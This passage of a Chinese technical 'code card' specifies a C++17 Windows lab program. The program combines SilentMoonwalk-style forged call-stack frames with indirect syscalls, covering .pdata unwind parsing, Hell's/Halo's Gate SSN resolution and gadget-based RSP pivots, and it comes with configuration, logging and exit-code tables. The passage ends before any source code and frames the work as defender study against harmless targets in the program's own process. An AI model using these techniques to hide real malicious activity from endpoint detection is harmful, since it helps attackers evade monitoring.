# 系统调用 + 调用栈伪造组合（SilentMoonwalk 风格栈帧构造）（R-C2X-213）
语言/运行时：C++17（MSVC 19.3x x64；单文件，运行时发射 x64 机器码跳板，无需外部 `.asm`） ｜ 平台与架构：Windows 10/11 x64（原生 AMD64，不含 WOW64/ARM64） ｜ 依赖与版本：Windows SDK 10.0.22621（`kernel32.lib`）、MSVC 19.3x（VS 2022 x64 工具集）、`ntdll.dll`/`kernel32.dll`/`kernelbase.dll` 导出表与 `.pdata`/`UNWIND_INFO` ｜ 前提与权限：仅自有隔离靶场进程内运行，无需管理员权限与跨进程权限；CET Shadow Stack、CFG 严格拦截与 ACG 未禁止本卡内存跳板路径（启用时在跳转前拒绝，仅允许 `--selftest`）；ntdll 与系统模块版本匹配 ｜ 动作：`解析 kernel32/ntdll 的 .pdata（RUNTIME_FUNCTION）与 UNWIND_INFO，计算 BaseThreadInitThunk/RtlUserThreadStart 及 <FAKE_FRAME_FUNCS> 指定帧的栈帧大小与槽位布局 → 在当前栈预留区（或 --alloc-stack 自建栈）写入返回地址、0x20 影子空间、栈参数与 Rbp 链合成帧，并以真实 RtlVirtualUnwind 逐帧复算确认 → 用 pop rsp/add rsp,X; ret gadget 或 RtlRestoreContext 把 RSP 切到合成栈 → 以 210/211 风格的 ntdll syscall; ret 网关（SSN 解析兼容 208–211）执行白名单 Nt* 调用 → 叶子恢复桩复位原 RSP/RBP 与上下文、清零合成栈` ｜ 占位符：`<TARGET_NT_FUNCTION>`、`<FAKE_FRAME_FUNCS>`、`<STACK_SPOOF_DEPTH>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-213 的完整可编译 C++17 单文件实现，源文件保存为 `SilentMoonwalk栈帧构造.cpp`（UTF-8 无 BOM）。它面向防守方与学习者，在**自有隔离靶场进程**内把「SilentMoonwalk 风格的动态 `.pdata` 帧构造与脱同步栈」和「210/211 式间接系统调用」组合起来，解释为什么单独使用间接 syscall 会留下「`syscall` RIP 在 ntdll、但栈顶返回地址落在自有模块/通用桩」的破绽，以及合成帧为什么能让 `RtlVirtualUnwind`/ETW StackWalk 看到一条看似合法的 `BaseThreadInitThunk`/`RtlUserThreadStart` 链。机制依据库内 [调用栈欺骗：机制与源码拆解](../../../../检测响应/终端检测机制深挖/调用栈欺骗/机制与源码拆解.md) 第 2–6 节、[检测映射](../../../../检测响应/终端检测机制深挖/调用栈欺骗/检测映射.md) 与上游 SilentMoonwalk 固定提交 `c9ad49f9d0a0e84c6345a991b82e011b03f6f8a6`（BSD-3-Clause）的静态阅读；代码为本卡原创重写，不复制上游源码或汇编。

程序只执行两个无害白名单目标（当前进程、不访问其他进程与网络）：默认 `NtQueryInformationProcess` 查询当前进程 `ProcessBasicInformation`（5 个参数，专门验证第 5 个栈参数落在合成栈 `[RSP+0x28]` 处）或 `NtClose` 关闭本程序刚创建的一个自建事件句柄。栈切换提供三种可对照方式：`--pivot poprsp`（默认，经 `.pdata` 覆盖区内的 `pop rsp; ret` gadget 切换 `RSP`）、`--pivot addsp`（`pop rsp` 落到合成栈后再经 `add rsp, X; ret` gadget 跨过桥接槽进入执行桩）与 `--pivot rtlrestore`（`ntdll!RtlRestoreContext` 恢复预置 `CONTEXT` 切换 `RSP`/`Rip`/`Rbp`）。程序不改写 `ntdll`/`kernel32` 内存或 `.pdata`、不解钩、不创建远程线程、不读写第三方进程内存、不访问外部网络，不提供真实载荷或针对第三方 EDR 的部署配置；示例只使用本机回环/本机自有进程概念与占位符，不含真实域名、公网 IP、密钥或令牌。

配置注入、JSON Lines 日志、退出码与短码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」；写法与注释按 [写作规范](../../../../../项目文档/写作规范.md)。证据状态为 **`文档核对`**：本卡仅做静态撰写与库内源码/官方文档核对，**未在 Windows 上编译、未运行、未采集 ETW-TI/Sysmon 实机事件**，不写成 `靶场实测`。与相邻卡的关系：SSN 解析可对照 [208 FreshyCalls](../syscall/FreshyCalls排序解析SSN.md)、[209 TartarusGate](../syscall/TartarusGate跳转提取SSN.md) 与 [210 RecycledGate](../syscall/RecycledGate复用网关.md)，间接桩 `mov r10, rcx; mov eax, SSN` 语义对应 [R-C2X-211 间接系统调用桩](../syscall/间接系统调用桩.md)，本卡内嵌等价的 `mov r10, rcx` 后 `jmp r11` 进入 ntdll `0F 05 C3` 网关逻辑；纯本模块叶子恢复链对照 [R-C2X-36 调用栈伪造](../../../../检测响应/免杀与终端规避/代码卡/规避/spoof/调用栈伪造.md) 与 [R-C2X-161 间接系统调用与栈伪造注入](../间接系统调用与栈伪造注入.md)，挂起线程预置栈帧路线见同目录 `挂起线程栈帧伪造.md`（R-C2X-214）。

### 调用链关键约定与易错点

1. **`.pdata` 与 `RUNTIME_FUNCTION`/`UNWIND_INFO` 的结构约束**。x64 PE 的异常目录位于可选头 `DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION]`（编号 3，见库内 [pe-format.md](../../../../检测响应/终端检测机制深挖/调用栈欺骗/上游原文/win32/desktop-src/Debug/pe-format.md) `#the-pdata-section`）。每个 `RUNTIME_FUNCTION` 为 12 字节（`BeginAddress`、`EndAddress`、`UnwindData` 三个 32 位 RVA），描述一个非叶函数；`UnwindData` 指向 `UNWIND_INFO`：首字节低 3 位 `Version`、高 5 位 `Flags`（bit0 `EHANDLER`、bit1 `UHANDLER`、bit2 `CHAININFO`），随后 `SizeOfProlog`、`CountOfCodes`（以 **2 字节 slot** 为单位计数，含多 slot 指令的附加槽）、`FrameRegister`（低 4 位）与 `FrameOffset`（高 4 位，单位为 16 字节）各 1 字节，再接 `CountOfCodes` 个 `UNWIND_CODE`（首字节 `CodeOffset`，次字节低 4 位 `UnwindOp`、高 4 位 `OpInfo`）。本卡显式拒绝 `Size % 12 != 0`（上游 SilentMoonwalk `size/12` 直接整除会静默丢尾项，`SilentMoonwalk.cpp:61`）、非 `IMAGE_FILE_MACHINE_AMD64` 映像、`Version` 不在 `{1,2}` 的表项和 `CHAININFO` 链式表项。

2. **合成帧地址必须落在 `.pdata` 有覆盖的代码区间，且避开尾声**。回溯器（`RtlVirtualUnwind`、ETW StackWalk、内核栈回溯）拿到一个 `Rip` 后先用 `RtlLookupFunctionEntry` 查 `RUNTIME_FUNCTION`；查不到时按叶函数规则取 `[Rsp]` 作上一帧 RIP 并把 `Rsp` 加 8，查到则按 `UNWIND_CODE` 逆推 `Rsp` 与各非易失寄存器。若伪造返回地址落在没有任何 `.pdata` 覆盖的私有页、数据段或未注册内存里，回溯器会把它当叶函数处理或直接中断，导致伪造链在错误位置断开或露出匿名内存帧。若返回地址恰好落在函数尾声（`ret`、`ret n`、`rep ret`、`add rsp, imm; ret`、跳出函数的 `jmp`、`rex.w jmp reg`，见库内 [RtlVirtualUnwind 文档](../../../../检测响应/终端检测机制深挖/调用栈欺骗/上游原文/sdkapi/sdk-api-src/content/winnt/nf-winnt-rtlvirtualunwind.md) 第 161–168 行），`RtlVirtualUnwind` 会按「函数已在返回途中」走另一套恢复逻辑，算出的 `Rsp` 与按 prolog 推算的不一致。因此本卡不硬编码 `+0x14`/`+0x21`（SilentMoonwalk 上游硬编码偏移在 Win10 21H2 以外版本会漂移），而是在 `[BeginAddress+SizeOfProlog, EndAddress)` 内扫描 `E8 rel32` 与 `FF 15 disp32` 调用点，取下一条指令地址作为返回点候选，并用**真实 `RtlVirtualUnwind` 在临时缓冲上做探针**比对本卡 `UNWIND_CODE` 模型算出的返回槽与 RBP 恢复结果，两者完全一致才采用；找不到候选即退出 3（`E_VERIFY`），不凑数。

3. **`UNWIND_CODE` 逆序语义、帧大小与 RBP 链槽位**。`UNWIND_CODE` 数组按 prolog 的**逆序**排列（下标 0 是 prolog 最后一条指令，展开时从下标 0 向高处理）。`UWOP_PUSH_NONVOL`（0）在回溯时表示「从当前栈槽恢复该非易失寄存器」，每个槽 8 字节；`OpInfo` 是寄存器号（`RBP=5`、`RSP=4`，遇到 `push rsp` 直接判非法）；`UWOP_ALLOC_SMALL`（2）分配 `OpInfo*8+8` 字节；`UWOP_ALLOC_LARGE`（1）在 `OpInfo=0` 时从后续 1 个 slot 读「分配字节数 ÷ 8」再乘 8（占 2 槽），`OpInfo=1` 时从后续 2 个 slot 读 32 位原始字节数（占 3 槽）；`UWOP_SAVE_NONVOL`（4）/`SAVE_XMM128`（8）各占 2 槽、只移动下标不改 `Rsp` 总量（BIG 变体 5/9 各占 3 槽）；`UWOP_PUSH_MACH_FRAME`（10）占 1 槽、调整 `OpInfo==0 ? 40 : 48` 字节。对帧指针帧，`UWOP_SET_FPREG`（3）会让回溯用的 `Rsp` 脱离线性栈分配改由帧指针寄存器决定；本卡为让每帧栈槽偏移可精确闭式求解，**保守拒绝一切含 `UWOP_SET_FPREG`（3）的函数**，同时拒绝 `UWOP_EPILOG`（6）、`RBP` 经 `SAVE_NONVOL`（4）以 MOV 方式保存（非 push 槽位偏移语义）与未知 opcode 的表项，记 `frame.reject` 后退出 3，而不像上游解析器那样跳过 opcode 后拿错误的帧大小去排帧。对线性 `RSP` 帧，模型先求 prolog 栈调整总量 `B`（`PUSH_NONVOL` 各 8 字节 + `ALLOC_*` 分配字节 + `PUSH_MACH_FRAME` 的 40/48 字节），再从展开起始的 `body RSP`（`rspIn - B`）以偏移 `0` 逐条模拟 `UNWIND_CODE`：每遇 `ALLOC_*` 累加偏移，每遇 `PUSH_NONVOL` 把当前偏移记为寄存器恢复槽位置后再加 8；全部走完偏移必须恰好等于 `B`，返回地址槽位于 `body RSP + B`，下一帧展开起点 `Rsp` 为 `body RSP + B + 8`。RBP 链通过 `PUSH_NONVOL` 的 `OpInfo == 5` 槽位建立：非最外层帧在该槽写合成栈内下一层指针，最外层帧写回真实调用方 RBP、返回地址槽写 `0` 作为回溯终止符（同 SilentMoonwalk Synthetic 的 `push 0` 截断手法）；若同一函数多次保存 RBP，数组序最后的槽覆盖先前的槽，与真实寄存器覆盖顺序一致。

4. **0x20 影子空间、栈参数与帧槽不重叠**。Windows x64 ABI 规定前 4 个整型参数放 `RCX`/`RDX`/`R8`/`R9`，调用方在 `call` 前预留 32 字节影子空间；进入被调函数瞬间 `RSP % 16 == 8`，`[RSP]` 是返回地址，`[RSP+8 .. RSP+0x27]` 为 0x20 影子空间（归被调方使用、可被覆写），第 5 个及以后参数依次位于 `[RSP+0x28]`、`[RSP+0x30]`……。当 `syscall` 在 `synthTopRsp`（`% 16 == 8`）处执行时：`[synthTopRsp]` 放本卡叶子恢复桩 `RestoreStub`（供 `syscall; ret` 的 `ret` 真正弹回并恢复现场）；内核/回溯器从 ntdll 桩展开一帧后落到 `synthTopRsp + 8`，`RestoreStub` 是无 `.pdata` 的叶桩，按叶函数规则再取 `[synthTopRsp + 8]` 作为第 1 个伪造帧的返回地址。因此 `[synthTopRsp+8]` 同时充当 ntdll 桩的影子空间第 0 槽（ABI 允许覆写），而第 5 个栈参数所在的 `[synthTopRsp+0x28]` 及其后槽位与伪造链返回槽严格做区间重叠检查；默认 `NtQueryInformationProcess` 的第 5 参数 `ReturnLength` 指针就放在 `[synthTopRsp+0x28]`，可实证合成栈上的参数传递没有被假帧覆盖。展开过程中 `UWOP_SAVE_*`/`PUSH_NONVOL` 恢复进**回溯用 CONTEXT 副本**的其他非易失寄存器只是元数据写入，不会修改 CPU 实时寄存器；CPU 侧本卡跳板只改易失寄存器与 `RBP`，`RBP` 在跳板入口另存并在恢复桩还原。

5. **三种 RSP 切换路径与「CPU 执行路径 ≠ 回溯路径」的脱同步核心**。SilentMoonwalk 的本质是让硬件 `ret` 走一条能回到真实代码的控制流路径，而让按 `.pdata` 展开的回溯器沿另一条读取伪造帧的路径（见库内 [DesyncSpoofer 注释](../../../../检测响应/终端检测机制深挖/调用栈欺骗/拆解注释/SilentMoonwalk-DesyncSpoofer.asm注释.md) 与 [SyntheticSpoofer 注释](../../../../检测响应/终端检测机制深挖/调用栈欺骗/拆解注释/SilentMoonwalk-SyntheticSpoofer.asm注释.md)）。本卡三种 `--pivot` 最终都使 CPU 在 `syscall` 瞬间处于同一状态（`Rip = ntdll` 网关 `syscall` 指令、`Rsp = synthTopRsp`、`Rbp = InitRbp`），因此正式跳转前的 `RtlVirtualUnwind` 预校验与 ETW 采样现场一致：① `poprsp`：`pop rsp; ret`（字节 `5C C3`）的 `pop rsp` 把 `RSP` 装为 `synthBase`（x64 `pop rsp` 语义以弹出的值覆盖递增后的 RSP），随后的 `ret` 弹出 `[synthBase]` 进入 `ExecSyscallStub`，此时 `RSP = synthBase + 8 = synthTopRsp`；② `addsp`：`[synthBase]` 放本卡在 `.pdata` 覆盖函数体内搜到的 `add rsp, X; ret`（`48 83 C4 XX C3`，选 `X % 16 == 8`），gadget 跳过桥接填充槽后 `ret` 进入 `ExecSyscallStub`，此时 `RSP = synthBase + 16 + X = synthTopRsp`；③ `rtlrestore`：先 `RtlCaptureContext` 备份真实上下文生成 `g_restoreCtx`，只改 `Rip = ExecSyscallStub`、`Rsp = synthTopRsp`、`Rbp = InitRbp` 并保留 `CONTEXT_FULL`，再调用 `ntdll!RtlRestoreContext(&g_restoreCtx, NULL)` 一次性恢复全部寄存器切到合成栈。`ExecSyscallStub` 全程**不压栈、不弹栈**，只从全局 `SwitchCtx` 装入 `RCX/RDX/R8/R9` 与 `RBP`、执行 `mov r10, rcx` 和装载 SSN 到 `EAX`，最后 `jmp` 到 ntdll `GateAddr`（`0F 05 C3`）；`syscall` 后 ntdll 内的 `ret` 弹出 `[synthTopRsp]` 的 `RestoreStub`，`RestoreStub` 用 `g_ctx.SavedRsp`/`SavedRbp` 复位原栈与 `RBP` 并 `ret` 回 C++ 调用点，不改 `RAX` 中的 `NTSTATUS`。

6. **与 208–211 SSN 解析及间接 syscall 的组合关系**。本卡默认使用 Hell's Gate 读取目标 `Nt*` 入口的 `4C 8B D1 B8 <imm16> 00 00` 直接 SSN；入口被 `E9`/`FF 25`/`EB`/`CC` 覆盖时按 Halo's Gate/Tartarus Gate 思路在按地址升序的 `Nt*` 导出表上向前后搜索 `±1..256` 个干净邻居桩，用「邻居 SSN ± 距离」并核对平均桩间距在 `0x10–0x40`（8 的倍数）推算目标 SSN，全部失败退出 3（`E_VERIFY`），绝不降级为 Win32 API。定位 `GateAddr` 时优先在目标桩前 32 字节内找 `0F 05 C3`（`syscall; ret`）：找到时 `syscall` 指令 RIP 落在目标 `Nt*` 自己的桩内，RIP 所在桩 SSN 与 `eax` 中的 SSN 一致（优于借用邻居桩）；仅当目标桩内 `0F 05 C3` 被破坏时才借干净邻居桩的 `syscall; ret` 并记 `gate.borrow`（WARN），此时 RIP 桩与 SSN 不一致正是库内 [直接与间接系统调用检测映射](../../../../检测响应/终端检测机制深挖/直接与间接系统调用/检测映射.md) 第 3 节第 2 条的判据。换成 208 FreshyCalls（按导出地址排序下标求 SSN）、209 TartarusGate（扫描 `jmp` 模式）或 210 RecycledGate（`PrepareSyscall`/`DoSyscall` 复用 `<RECYCLED_GATE>`）只需替换「求 SSN 与网关地址」这一层，上层合成帧布局与恢复桩完全不变；本卡跳板内嵌了 211 的 `mov r10, rcx; mov eax, SSN; jmp <GADGET_ADDR>` 语义（仅把末尾改为直接 `jmp r11` 到 ntdll 网关，参数与 `R10` 装配完全相同）。

7. **默认合成栈放在当前线程栈预留区 vs `--alloc-stack` 自建栈**。默认模式用 `GetCurrentThreadStackLimits` 取 TEB 栈界（低界 `StackLimit`、高界 `StackBase`），在当前 `Rsp` 下方至少留出 16 KiB 活跃栈间隔后选一块 16 字节对齐区间写合成帧，并检查 `VirtualQuery` 每页均为 `MEM_COMMIT`、可读写、非 `PAGE_GUARD`，且 `synthTopRsp` 距 `StackLimit` 至少 32 KiB（给系统调用和潜在 SEH 派发向下生长留足空间）。这样伪造窗口内 `RSP` 仍在 TEB 合法栈范围内，内核不会因栈指针越界直接截断回溯；链本身（指向 `BaseThreadInitThunk`/`RtlUserThreadStart` 的返回点）仍是假的。若显式加 `--alloc-stack`，程序改用 `VirtualAlloc` 分配 64 KiB 独立 RW 合成栈，此时 `RSP` **落在 TEB `StackLimit..StackBase` 之外**：内核栈回溯器会校验用户栈地址范围并可能提前停止回溯，内核读取第 5+ 个栈参数若跨未提交页/保护页会触发 `STATUS_ACCESS_VIOLATION` 或 `STATUS_STACK_OVERFLOW`（内核拦截分支），防守方也能直接用「`RSP` 不在线程栈范围」判定异常。这正是「栈指针范围异常」观测点的正反对照实验。

8. **失败分支：CET 影子栈、CFG/ACG、unwind 版本/架构与栈对齐**。① CET 用户态 Shadow Stack 在 `call` 时向硬件影子栈压入返回地址，`ret` 时强制比对普通栈与影子栈：本卡 `call PivotStub` 只压入真实返回地址，而 `syscall; ret` 弹出合成栈上的 `RestoreStub`，影子栈不匹配必触发 `#CP`（常表现为 `STATUS_STACK_BUFFER_OVERRUN`/`0xC0000409` 快速失败或直接终止进程，VEH 未必能消费）。因此程序用 `GetProcessMitigationPolicy` 查询 `ProcessUserShadowStackPolicy`，`EnableUserShadowStack` 非 0 时正式模式在分配跳板前拒绝（退出 3 `E_VERIFY`，`cet.reject`），只允许 `--selftest`。② 启用 CFG（`EnableControlFlowGuard`）时本卡对函数体中部 gadget 的间接跳转可能被 CFG 位图拦截，保守起见正式模式同样拒绝（`cfg.reject`）；ACG 禁止动态代码生成时无法把跳板页改为可执行，预检 `ProhibitDynamicCode` 拒绝（`acg.reject`）。③ `UNWIND_INFO` 版本非 1/2、含 `CHAININFO`/`UWOP_EPILOG`/`UWOP_SET_FPREG` 或 RBP `SAVE_NONVOL`、`.pdata` 大小非 12 的倍数、模块非 AMD64 或进程为 WOW64 都在构造前拒绝（`E_VERIFY`）。④ 合成帧或 `synthTopRsp` 不满足 `% 16 == 8`、槽位越出预留区、超出 TEB 栈界或栈参数区重叠时，在写线程栈或跳转前拒绝；`--selftest` 另用故意越界的假地址跑一遍边界拒绝测试，验证 `stack.reject` 分支有效而不真正切换 `RSP`。

9. **返回后恢复上下文与采样窗口限制**。伪造链只在目标 `syscall` 执行（内核处理与返回 ntdll 之前）这一短暂窗口内位于当前 `RSP` 上方。`RestoreStub` 复位 `RSP`/`RBP` 后，C++ 代码立即关闭 VEH、用 `SecureZeroMemory` 清零合成栈预留字节（消除栈上残留的伪造返回地址与 RBP 链指针，供内存/事后扫描对比）并释放可执行跳板页。因此采样时刻在窗口之外的 ETW/Sysmon 事件看不到这条假链，而同一线程在窗口内外的相邻事件会出现栈帧数量与深度的突变；CET `#CP` 或栈破坏超出 VEH 可恢复范围时以隔离靶场进程终止/虚拟机快照回滚为最终兜底。

## 配置、占位符与日志

只列本卡用到的占位符：D02 固定表中的 `<CONFIG_FILE>` 与 `<LOG_LEVEL>`，以及清单行指定、按 D02 命名规则在卡内声明的 `<TARGET_NT_FUNCTION>`、`<FAKE_FRAME_FUNCS>`、`<STACK_SPOOF_DEPTH>`（跨卡复用前应先登记 D02 第 2 节并同步 D18 术语表）。尖括号写法只出现在卡头与说明文字，不写进源码常量；源码内默认值宏对应第 4 层编译期兜底。

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- | --- |
| `<TARGET_NT_FUNCTION>`（本卡声明） | string，默认 `NtQueryInformationProcess`；白名单 `NtQueryInformationProcess`、`NtClose` | `target_nt_function` | `CSKF_TARGET_NT_FUNCTION` | `CSKF_TARGET_NT_FUNCTION_DEFAULT` | `--target-function` | 要经间接 syscall 调用的 `Nt*` 导出名；限制为已知原型的两个无害函数，避免任意 `Nt*` 参数猜测破坏进程 |
| `<FAKE_FRAME_FUNCS>`（本卡声明） | string，默认 `kernel32.dll!BaseThreadInitThunk,ntdll.dll!RtlUserThreadStart`；2–16 个逗号分隔的 `模块.dll!导出函数` | `fake_frame_funcs` | `CSKF_FAKE_FRAME_FUNCS` | `CSKF_FAKE_FRAME_FUNCS_DEFAULT` | `--fake-funcs` | 候选合成帧清单，顺序为**内层在前、外层在后**；只取 `System32` 下已加载或可按 System32 搜索加载模块的导出，函数须被 `.pdata` 覆盖且模型探针通过 |
| `<STACK_SPOOF_DEPTH>`（本卡声明） | uint32，默认 `2`；1–16 且不超过 `<FAKE_FRAME_FUNCS>` 条目数 | `stack_spoof_depth` | `CSKF_STACK_SPOOF_DEPTH` | `CSKF_STACK_SPOOF_DEPTH_DEFAULT` | `--depth` | 实际写入合成栈的伪造帧层数，取 `<FAKE_FRAME_FUNCS>` 前 `depth` 项；外层最后一帧之后写 `0` 终止符 |
| `<CONFIG_FILE>`（D02 2.4） | path，默认 `./cskf.json`；`--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选扁平 JSON 配置；≤1 MiB，UTF-8 无 BOM，顶层对象，拒绝重复键与嵌套结构 |
| `<LOG_LEVEL>`（D02 2.4） | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | `stderr` JSON Lines 过滤阈值，低于该级别不写 |

本卡自有命令行专有选项（不是占位符，不走四层合并）：`--pivot <poprsp|addsp|rtlrestore>`（RSP 切换方式，默认 `poprsp`）、`--alloc-stack`（用 `VirtualAlloc` 自建 64 KiB 合成栈代替当前线程栈预留区，观察 RSP 越出 TEB 栈界的效应）、`--selftest`（只读自检，不分配可执行页、不写线程栈、不安装 VEH、不执行任何 `syscall`）与 `--help`。

合并顺序：命令行 > `CSKF_*` 环境变量（非空才生效）> JSON 字段 > 编译期默认宏。默认配置文件不存在时跳过文件层并记 WARN；显式 `--config`/`CSKF_CONFIG` 不存在退出 1（`E_ARG`），读取被拒退出 4（`E_PERM`），其他 I/O 失败退出 2（`E_INTERNAL`）；JSON 语法错误、BOM、非 UTF-8、内嵌 NUL、重复键、嵌套对象/数组、非扁平标量、顶层非对象、空文件、超 1 MiB 退出 3（`E_JSON`）；已知字段类型不符（如 `stack_spoof_depth` 写成字符串或 `log_level` 写成数字）或环境变量/JSON 数值解析失败退出 3（`E_VERIFY`）；`--depth` 越界、`<TARGET_NT_FUNCTION>` 不在白名单、`<FAKE_FRAME_FUNCS>` 格式非法或条目数小于深度、`<LOG_LEVEL>` 非枚举、`--pivot` 非法、显式配置路径为空或超 260 字符退出 1（`E_ARG`）。未知 JSON 字段忽略并只记一次计数 WARN，不打印字段名与值。

隔离靶场 `cskf.json` 示例（仅含本卡 4 个 JSON 字段，合法 JSON，可用 `jq -e . cskf.json` 校验）：

```json
{
  "target_nt_function": "NtQueryInformationProcess",
  "fake_frame_funcs": "kernel32.dll!BaseThreadInitThunk,ntdll.dll!RtlUserThreadStart",
  "stack_spoof_depth": 2,
  "log_level": "INFO"
}
```
条件：仅在隔离靶场临时目录使用，不含真实令牌、凭据与主机信息；测试后删除，不提交入库；默认配置路径不存在时跳过 JSON 层并全部回退到默认值。
检测/噪声：读取配置文件只产生普通文件读取行为，不改系统模块与线程栈；`config.loaded` 只记合并后的目标函数名、深度、帧层数、pivot 与日志级别，不打印配置原文或绝对地址。

`stderr` 日志按 D02 第 4 节输出 JSON Lines，不新增固定字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `smwframe`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字符）；可选 `err`、`bytes`（合成栈/链预留字节数）、`duration_ms`。事件名：`config.loaded`、`config.unknown`、`config.default_missing`、`fatal`、`selftest.begin`、`selftest.ok`、`pdata.parsed`、`frame.resolved`、`frame.reject`、`ssn.resolved`、`ssn.neighbor`、`gate.located`、`gate.borrow`、`gadget.located`、`mitigation.checked`、`cet.reject`、`cfg.reject`、`acg.reject`、`stack.bounds`、`stack.reject`、`code.emitted`、`code.protected`、`chain.built`、`chain.verified`、`chain.reject`、`veh.install`、`veh.exception`、`veh.restore`、`spoof.begin`、`spoof.done`、`stack.zeroed`、`cleanup.done`。以下是一条虚构的 `--selftest` 成功流程日志示例（时间戳、RVA、帧大小均为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.100Z","level":"INFO","component":"smwframe","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: target=NtQueryInformationProcess depth=2 frames=2 pivot=poprsp log_level=INFO selftest=1"}
{"ts":"2026-12-23T08:00:00.104Z","level":"INFO","component":"smwframe","event":"pdata.parsed","session_id":"","task_id":"","rc":0,"msg":"exception directory ok: module=ntdll.dll entries=2451 size_multiple_of_12=1"}
{"ts":"2026-12-23T08:00:00.106Z","level":"INFO","component":"smwframe","event":"frame.resolved","session_id":"","task_id":"","rc":0,"msg":"frame 0: kernel32.dll!BaseThreadInitThunk frame_bytes=0x38 rbp_slot=yes ret_rva=0x1a42"}
{"ts":"2026-12-23T08:00:00.108Z","level":"INFO","component":"smwframe","event":"ssn.resolved","session_id":"","task_id":"","rc":0,"msg":"NtQueryInformationProcess ssn=0x19 method=hellsgate hooked=0"}
{"ts":"2026-12-23T08:00:00.110Z","level":"INFO","component":"smwframe","event":"chain.verified","session_id":"","task_id":"","rc":0,"msg":"RtlVirtualUnwind verified: stub->leaf->2 fake frames->0 rbp_chain=1"}
{"ts":"2026-12-23T08:00:00.112Z","level":"INFO","component":"smwframe","event":"selftest.ok","session_id":"","task_id":"","rc":0,"msg":"selftest passed: no exec page, no RSP switch, no target syscall; 2 stack.reject expected"}
```
条件：仅在已授权隔离靶场运行；`stderr` 由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验。
检测/噪声：日志为本程序自产记录，不是系统遥测；`msg` 只含函数名、相对 RVA/偏移、SSN、帧大小与计数，不打印绝对栈地址、配置原文或敏感数据。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 全部只读检查与负向边界测试通过；正式模式目标 `syscall` 返回成功（`NtQueryInformationProcess` 还核对返回长度与 `PebBaseAddress`）且恢复桩复位 RSP/RBP、清理完成 |
| 1 | `E_ARG` | 未知参数或缺值；`<LOG_LEVEL>` 非枚举；`<TARGET_NT_FUNCTION>` 非白名单；`<FAKE_FRAME_FUNCS>` 格式/条目数非法或与 `<STACK_SPOOF_DEPTH>` 不匹配；深度非 1–16；`--pivot` 非法；显式配置文件不存在或路径长度非法 |
| 2 | `E_INTERNAL` | ntdll 的 `Rtl*` 导出解析缺失；非权限类配置文件读写失败；跳板/自建栈/测试事件创建 `VirtualAlloc`/`CreateEventW` 失败（非拒绝访问）；VEH 安装失败；跳板字节编码自检不通过 |
| 3 | `E_JSON` / `E_VERIFY` | JSON 语法/BOM/UTF-8/重复键/嵌套/超 1 MiB 等错误（`E_JSON`）；字段类型不符或环境变量数字解析失败（`E_VERIFY`）；非原生 x64 或 WOW64；CET/CFG/ACG 拦截（`cet.reject`/`cfg.reject`/`acg.reject`）；`.pdata` 非 12 倍数、超出映像、`UNWIND_INFO` 版本/opcode/CHAININFO 不支持、返回点探针失败（`frame.reject`）；SSN 无法解析、目标桩与邻居均无 `0F 05 C3`、`pop rsp`/`add rsp,X; ret` gadget 缺失；栈余量不足/越出 TEB 栈界或保护页（`stack.reject`）；帧槽与保护槽重叠、`RtlVirtualUnwind` 构建期探测或原位全链预校验不符（`chain.reject`）；VEH 捕获异常并完成栈复位（`veh.exception`/`veh.restore`）；目标调用返回失败 NTSTATUS |
| 4 | `E_PERM` | 配置文件读取权限被拒；`VirtualProtect`/`VirtualAlloc` 返回 `ERROR_ACCESS_DENIED`；目标 `syscall` 返回 `STATUS_ACCESS_DENIED`（`0xC0000022`） |

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS SilentMoonwalk栈帧构造.cpp kernel32.lib /Fe:smwframe.exe`（MSVC 19.3x / VS 2022 x64 Native Tools 命令提示符；Windows SDK 10.0.22621；`RtlLookupFunctionEntry`/`RtlVirtualUnwind`/`RtlCaptureContext`/`RtlRestoreContext` 运行时从 ntdll 解析，无需 `ntdll.lib`；编译产物 `.obj`/`smwframe.exe` 不提交）。

校验：`jq -e . cskf.json >/dev/null && smwframe.exe --selftest --config cskf.json --log-level INFO 2>verify.jsonl && jq -c . verify.jsonl >/dev/null`（期望退出码 0、`stdout` 末行 `selftest ok`、`stderr` 含 `chain.verified` 与 `selftest.ok`；`--selftest` 全程只读，不切换 RSP、不执行 `syscall`；正式对照在隔离靶场内执行 `smwframe.exe --pivot poprsp`（或 `addsp`/`rtlrestore`，另可加 `--alloc-stack`）并采集 ETW-TI/StackWalk 或 Sysmon 10 `CallTrace` 对照，本卡未实测）。

## 代码单元

源码按职责分为 16 段，下方每段依次给出解析、代码块与紧邻的 `条件：`、`检测/噪声：` 两行；各段按源码顺序拼合（去掉各块首行 `SilentMoonwalk栈帧构造.cpp 第 n/16 段` 标注注释）即得单文件 `SilentMoonwalk栈帧构造.cpp`，由 `构建：` 命令直接编译。所有机器码在运行时写入自有 RW 页再统一改为 RX（跳板本身无 `.pdata`，按叶函数参与展开），跳板与 C++ 共享的字段偏移用 `offsetof` 取值并以 `static_assert` 约束标准布局。

### 1. 文件头、展开结构、`SwitchCtx` 共享块与全局声明

